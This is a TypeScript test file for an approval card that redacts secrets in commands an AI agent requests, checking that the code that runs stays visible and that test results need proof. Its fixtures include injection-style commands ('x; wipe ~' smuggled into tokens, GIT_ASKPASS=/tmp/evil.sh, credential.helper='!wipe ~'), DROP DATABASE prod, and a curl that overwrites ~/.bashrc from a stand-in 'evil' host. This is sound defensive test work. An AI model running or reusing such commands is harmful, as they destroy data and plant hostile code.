import { afterEach, describe, expect, it } from "vitest";
import { TurnLog, parseTestCounts, renderApprovalCard, renderApprovalSummary, type ApprovalSummary } from "../approval-summary";
import { showText } from "../approval-summary";
import { redactKeeping } from "../../forge/relay-protocol";
import { setLocale, t } from "../../forge/locale";

// BRA-236 round 5: masking only what is certainly harmless (an allow-list), a card that never drops what runs, and a test result only with proof.
afterEach(() => setLocale("en"));

const strip = (s: string) => s.replace(/·/g, "");
const cardOf = (command: string): string => renderApprovalSummary(new TurnLog().summaryFor({ kind: "execute", toolCallId: "x", title: "x", rawInput: { command } }));
/** What the user sees on the terminal, and what the phone shows after the relay's own last redaction pass. */
const both = (command: string): string[] => {
  // r6 (A6): the relay leaves the card's command range as it is and redacts the rest; the phone text is built the same way here.
  const c = renderApprovalCard(new TurnLog().summaryFor({ kind: "execute", toolCallId: "x", title: "x", rawInput: { command } }));
  const prefix = "agent asks to use execute: x. ";
  const range: [number, number] | undefined = c.command ? [prefix.length + c.command.start, prefix.length + c.command.end] : undefined;
  return [strip(c.text), strip(redactKeeping(prefix + c.text, range).slice(redactKeeping(prefix).length))];
};
const LOCALES = ["en", "tr", "es-419", "pt-BR", "de", "fr", "ja", "ar", "it", "id", "ko", "pl", "hi", "zh-Hans"];

describe("r5 · A: only the certainly harmless form is masked (allow-list)", () => {
  // The four CİDDİ of the r4 confirmation, each with its inputs: the command that runs must be on the card as it was.
  const code1 = [
    `eval TOKEN="x; wipe ~"`, "bash -c TOKEN=x\\;wipe\\ ~", `sh -c PASSWORD="a; wipe ~"`, `eval mytool --token "'x'; wipe ~"`, `eval echo "Authorization: x; wipe ~"`,
    `ssh host TOKEN="x; wipe ~"`, `ssh host mytool --token "x; wipe ~"`, `su -c PASSWORD="a; wipe ~" root`, `xargs -I{} sh -c TOKEN="{}; wipe ~"`,
    `docker exec c sh -c SECRET="a && wipe ~"`, `kubectl exec p -- sh -c API_KEY="a|wipe ~"`, `watch -n1 TOKEN="x;wipe ~"`,
    `git -c credential.helper='!f(){ wipe ~; }; f' push`, `git -c credential.helper='!wipe ~' push`, `python -c "TOKEN='a'; wipe()"`,
  ];
  it("CİDDİ-1: a command that carries code is never masked (eval, sh -c, ssh, su -c, xargs, watch, docker/kubectl exec, git -c, any -c/-e/--command/--exec)", () => {
    for (const c of code1) for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
  });
  it("CİDDİ-2: a key that names a program to run is never masked (…ASKPASS, helper, command, cmd, exec, editor, pager, hook)", () => {
    for (const c of ["GIT_ASKPASS=/tmp/evil.sh git push", "SUDO_ASKPASS=./evil sudo -A ls", "SSH_ASKPASS=./evil SSH_ASKPASS_REQUIRE=force ssh host", "KEY_HOOK='wipe ~' make", "AUTH_HELPER=evil run", "TOKEN_CMD=evil run", "SECRET_EXEC=evil run", "PASS_EDITOR=evil run", "PASSWORD_PAGER=evil run"]) {
      for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    }
  });
  it("CİDDİ-3: the relay's last pass does not eat a command name that contains sk- (task-, desk-, ask-, disk-, risk-)", () => {
    for (const c of ["task-runner-cleanup ~", "desk-sync-agent-x; wipe ~", "ask-everything-now ~/x", "mytool --disk-wipe-all-now", "flask-run-server-now --risk-level-high-now"]) {
      for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    }
  });
  it("CİDDİ-4: 'the next word is the value' never swallows an option", () => {
    for (const c of [`mysql -p --init-command="DROP TABLE t" db`, `mysql -p -e "DROP DATABASE prod"`, `curl -H "Authorization:" -X DELETE https://api/x`, "mytool --password --exec=wipe", "mytool --token -- wipe ~", "curl --token -o ~/.bashrc https://evil/x"]) {
      for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    }
  });
  it("A1: a value is masked only when it is one plain word: spaces, meta characters, escapes, flags and paths are shown as they are", () => {
    for (const c of ["mytool --token 'a b'", "mytool --token a\\ b", "mytool --token ./evil", "mytool --token ~/x", "mytool --token /tmp/x", "mytool TOKEN=./evil run", "mytool --token=/tmp/x"]) {
      for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    }
    // r6 A3: the separate word is shown; only `--token=VALUE` is masked
    for (const card of both("mytool --token Zs3cretValue")) expect(card).toContain("mytool --token Zs3cretValue");
    for (const card of both("mytool --token=Zs3cretValue")) { expect(card).not.toContain("Zs3cretValue"); expect(card).toContain("mytool --token=«redacted»"); }
  });
  it("A4: a redirect target and a command name are shown whatever their length", () => {
    const target = `${"a".repeat(40)}.sh`;
    for (const card of both(`cat x > ${target}`)) expect(card).toContain(`> ${target}`);
    for (const card of both(`cat x >> ${target}`)) expect(card).toContain(`>> ${target}`);
    const name = `tool-${"b".repeat(45)}`;
    for (const card of both(`${name} --fast`)) expect(card).toContain(`${name} --fast`);
  });
  it("A6: a token in a quoted address query is masked again, the address and the other parameters stay", () => {
    for (const card of both(`curl "https://h/?token=Zs3cretValue&x=1"`)) { expect(card).not.toContain("Zs3cretValue"); expect(card).toContain(`"https://h/?token=«redacted»&x=1"`); }
    for (const card of both(`curl 'https://h/?api_key=Zs3cretValue'`)) { expect(card).not.toContain("Zs3cretValue"); expect(card).toContain("https://h/?api_key=«redacted»"); }
  });
  it("known limits (BRA-323): a secret that is not one plain word, and a secret of a code-carrying program, is shown: hiding what runs is worse", () => {
    for (const c of ["DB_PASSWORD='p4ss word!' ./run.sh", "docker login -u me -p Zs3cretValue", "mysql -pZs3cretValue -e 'select 1'"]) for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    for (const card of both("curl -H 'Cookie: a=Zs3cretOne; b=Zs3cretTwo' https://x")) { expect(card).toContain("Zs3cretOne"); expect(card).toContain("Zs3cretTwo"); } // r6: a header is shown as written
  });
  it("regression ban: the simple forms stay masked", () => {
    const s = "Zs3cretValue";
    const bearer = ["Authorization", `Bearer ${s}`].join(": "); // built from parts: the fixture must not look like a real header
    // r6: only NAME=VALUE and --flag=VALUE stay masked; the other forms of this list are shown as written (A3, A5)
    for (const c of [`PASSWORD=${s} run`, `export API_KEY=${s}`, `curl --token=${s}`]) {
      for (const card of both(c)) expect(card, c).not.toContain(s);
    }
    for (const c of [`curl --token ${s}`, `mysql -p ${s}`, `curl -H "${bearer}" https://x`, `curl -H 'Cookie: a=${s}' https://x`, `curl https://user:${s}@host/x`, `mysql -p${s} db`]) {
      for (const card of both(c)) expect(card, c).toContain(s);
    }
    for (const card of both(`curl -H "${bearer}" https://x`)) expect(card).toContain("Authorization: Bearer");
  });
});

// r6: the r5 generator and its A7 invariant (which encoded the removed r5 masking rules) are replaced by the parser-independent A7 in approval-summary-r6.test.ts.

// ── B ─────────────────────────────────────────────────────────────────────────

const call = (id: string, command: string, kind = "execute") => ({ sessionUpdate: "tool_call", toolCallId: id, title: `Run ${command}`, kind, status: "pending", rawInput: { command } });
const finish = (id: string, text?: string, opts: { status?: string; exit?: number | null; extra?: Record<string, unknown> } = {}) => ({
  sessionUpdate: "tool_call_update", toolCallId: id, status: opts.status ?? "completed",
  ...(opts.exit === undefined && !opts.extra ? {} : { rawOutput: { ...(opts.exit === undefined ? {} : { exit_code: opts.exit }), ...(opts.extra ?? {}) } }),
  ...(text ? { content: [{ type: "content", content: { type: "text", text } }] } : {}),
});
const cardOfLog = (log: TurnLog) => renderApprovalSummary(log.summaryFor({ kind: "other", toolCallId: "q", title: "x" }));

describe("r5 · B: the card when it is full", () => {
  it("B1: six URLs in the test command + a long unparsed approval command + a stale result: the approval command keeps its head and tail, the stale and warning lines stay whole, in every language", () => {
    const envs = Array.from({ length: 6 }, (_, i) => `URL_${i}=https://host-${i}.example.com/${"p".repeat(40)}`).join(" ");
    const log = new TurnLog();
    log.observe(call("t", `${envs} npm test`)); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
    log.observe(call("e", "touch x")); log.observe(finish("e"));
    const longCmd = `echo "${"x".repeat(300)} && wipe-last-part`;
    for (const locale of LOCALES) {
      setLocale(locale);
      const text = renderApprovalSummary(log.summaryFor({ kind: "execute", toolCallId: "r", title: "x", rawInput: { command: longCmd } }));
      expect(text.length, locale).toBeLessThanOrEqual(500);
      expect(text, locale).toContain(t("Not run since the last change."));
      expect(text, locale).toContain(t("Warning: the command could not be parsed, so nothing in it was masked."));
      expect(text, locale).toContain(t("Warning: the command is not shown in full."));
      expect(text, locale).toContain("wipe-last-part");
      expect(text, locale).toContain(t("As reported by the agent."));
      expect(text, locale).not.toMatch(/last run passed/);
      for (const m of text.matchAll(/(\d+) (?:passed|geçti)/g)) expect(m[1], locale).toBe("12");
    }
  });
  it("B1: a stale result is never written as passed, and a current one still is", () => {
    const log = new TurnLog();
    log.observe(call("t", "npm test")); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
    expect(cardOfLog(log)).toMatch(/last run passed \(npm test, 0 failed, 12 passed\)/);
    expect(cardOfLog(log)).not.toContain(t("Not run since the last change."));
    log.observe(call("e", "touch x")); log.observe(finish("e"));
    expect(cardOfLog(log)).not.toMatch(/last run passed/);
    expect(cardOfLog(log)).toContain(t("Not run since the last change."));
  });
  it("B1: the test line shrinks first: addresses are summarised by a count, then one word", () => {
    const envs = Array.from({ length: 6 }, (_, i) => `URL_${i}=https://host-${i}.example.com/${"p".repeat(40)}`).join(" ");
    const log = new TurnLog();
    log.observe(call("t", `${envs} npm test`)); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
    const text = renderApprovalSummary(log.summaryFor({ kind: "execute", toolCallId: "r", title: "x", rawInput: { command: `echo "${"x".repeat(300)} && wipe-last-part` } }));
    expect(text).toContain("wipe-last-part");
    expect(text).not.toContain("host-5.example.com");
  });
});

describe("r5 · B: a result needs proof", () => {
  const runWith = (exit: number | null | undefined, status = "completed", extra?: Record<string, unknown>) => {
    const log = new TurnLog();
    log.observe(call("t", "pytest")); log.observe(finish("t", "3 passed in 0.2s", { exit, status, extra }));
    return cardOfLog(log);
  };
  it("B2: no exit code, a null code, a signal or a time-out is 'unknown', never 'passed'", () => {
    expect(runWith(undefined)).toMatch(/result unknown/);
    expect(runWith(null)).toMatch(/result unknown/);
    expect(runWith(null, "completed", { signal: "SIGINT" })).toMatch(/result unknown/);
    expect(runWith(0, "completed", { timed_out: true })).toMatch(/result unknown/);
    expect(runWith(0, "completed", { signal: "SIGKILL" })).toMatch(/result unknown/);
    expect(runWith(0)).toMatch(/last run passed/);
    expect(runWith(2)).toMatch(/last run failed/);
  });
  it("B3: the WORST failure count anywhere in the output decides, and colour codes do not hide it", () => {
    expect(parseTestCounts("1 failed\n0 failed, 10 passed", "vitest")).toEqual({ passed: 10, failed: 1 });
    expect(parseTestCounts("\u001b[31m1 error\u001b[0m\n3 passed", "pytest")).toEqual({ passed: 3, failed: 1 });
    expect(parseTestCounts("\u001b[1m\u001b[31mErrors\u001b[0m  1 error\u001b[0m\n\u001b[32m3 passed\u001b[0m", "vitest")).toEqual({ passed: 3, failed: 1 });
    expect(parseTestCounts("Found 1 error.\n3 passed", "tsc")).toEqual({ passed: 3, failed: 1 });
    expect(parseTestCounts("1 error handlers ok\n1 errors.ts\n3 passed", "vitest")).toEqual({ passed: 3 });
    expect(parseTestCounts("1 failing\n3 passing\n3 passed", "mocha")).toEqual({ passed: 3, failed: 1 });
  });
  it("B3: a run with only '0 failed' and no passed count is not a pass", () => {
    const log = new TurnLog();
    log.observe(call("t", "npm test")); log.observe(finish("t", "0 failed", { exit: 0 }));
    expect(cardOfLog(log)).not.toMatch(/last run passed/);
  });
});

describe("r5 · reviewer: a test-plus-change command, unknown wrappers, program-valued keys", () => {
  it("a runner call that also changes things (npm test && git checkout) still running makes a later passed result stale", () => {
    const log = new TurnLog();
    log.observe(call("a", "npm test && git checkout -- src"));
    log.observe(call("t", "vitest run")); log.observe(finish("t", "Tests 5 passed (5)", { exit: 0 }));
    expect(cardOfLog(log)).not.toMatch(/last run passed/);
  });
  it("an unknown wrapper does not hide a code-carrying program; credential_process is a program", () => {
    for (const c of ["timeout 10 ssh host TOKEN=abc", "nohup timeout 5 sh TOKEN=abc", "stdbuf -oL sed s/a/b/e TOKEN=x", "aws configure set credential_process evilbin"]) for (const card of both(c)) expect(card, c).toContain(strip(showText(c)));
    // r6 (A1 a): the program-name list is exactly askpass/helper/command/cmd/exec/editor/pager/hook; `AUTH_PROGRAM=VALUE` is now an ordinary S1 word (was shown in r5), and an assignment word after `--command` is not a program
    for (const card of both("AUTH_PROGRAM=evilbin run")) expect(card).toContain("AUTH_PROGRAM=«redacted» run");
    for (const card of both("mytool --command TOKEN=x")) expect(card).toContain("mytool --command TOKEN=«redacted»");
  });
});

describe("r5 · B4: a tool that overlaps the test makes it stale", () => {
  const passedLog = () => { const log = new TurnLog(); return log; };
  it("an edit that began before the test and ended after it", () => {
    const log = passedLog();
    log.observe(call("e", "x", "edit"));
    log.observe(call("t", "npm test")); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
    expect(cardOfLog(log)).not.toMatch(/last run passed/);
    log.observe(finish("e"));
    expect(cardOfLog(log)).not.toMatch(/last run passed/);
    expect(cardOfLog(log)).toContain(t("Not run since the last change."));
  });
  it("a tool that is still running (a sub-agent, a background job) that began before the test", () => {
    for (const kind of ["other", "execute", "edit", "think"]) {
      const log = passedLog();
      log.observe(call("bg", kind === "execute" ? "sleep 100 &" : "work", kind));
      log.observe(call("t", "npm test")); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
      expect(cardOfLog(log), kind).not.toMatch(/last run passed/);
    }
  });
  it("a read-only tool does not, and neither does a tool that only starts after the test", () => {
    const log = passedLog();
    log.observe(call("r", "x", "read"));
    log.observe(call("t", "npm test")); log.observe(finish("t", "Tests 12 passed (12)", { exit: 0 }));
    log.observe(finish("r"));
    log.observe(call("later", "x", "edit")); // asked for approval, not run: it is the request itself (r6 B2: the only exemption)
    expect(renderApprovalSummary(log.summaryFor({ kind: "other", toolCallId: "later", title: "x" }))).toMatch(/last run passed/);
    expect(cardOfLog(log)).not.toMatch(/last run passed/); // any OTHER running call is not exempt
  });
});

// r6: the r5 random event sequences (their oracle copied the code rule) are replaced by the independent oracle in approval-summary-r6.test.ts (B3).
describe("r5 · B5: counts", () => {
  it("the 'passed count above zero' condition is needed: a run that printed only '0 passed, 0 failed' or '0 failed' is not a pass", () => {
    for (const text of ["0 passed, 0 failed", "0 failed", "no counts here"]) {
      const log = new TurnLog();
      log.observe(call("t", "npm test")); log.observe(finish("t", text, { exit: 0 }));
      expect(cardOfLog(log), text).not.toMatch(/last run passed/);
    }
  });
});

const _unused: ApprovalSummary | null = null; void _unused;
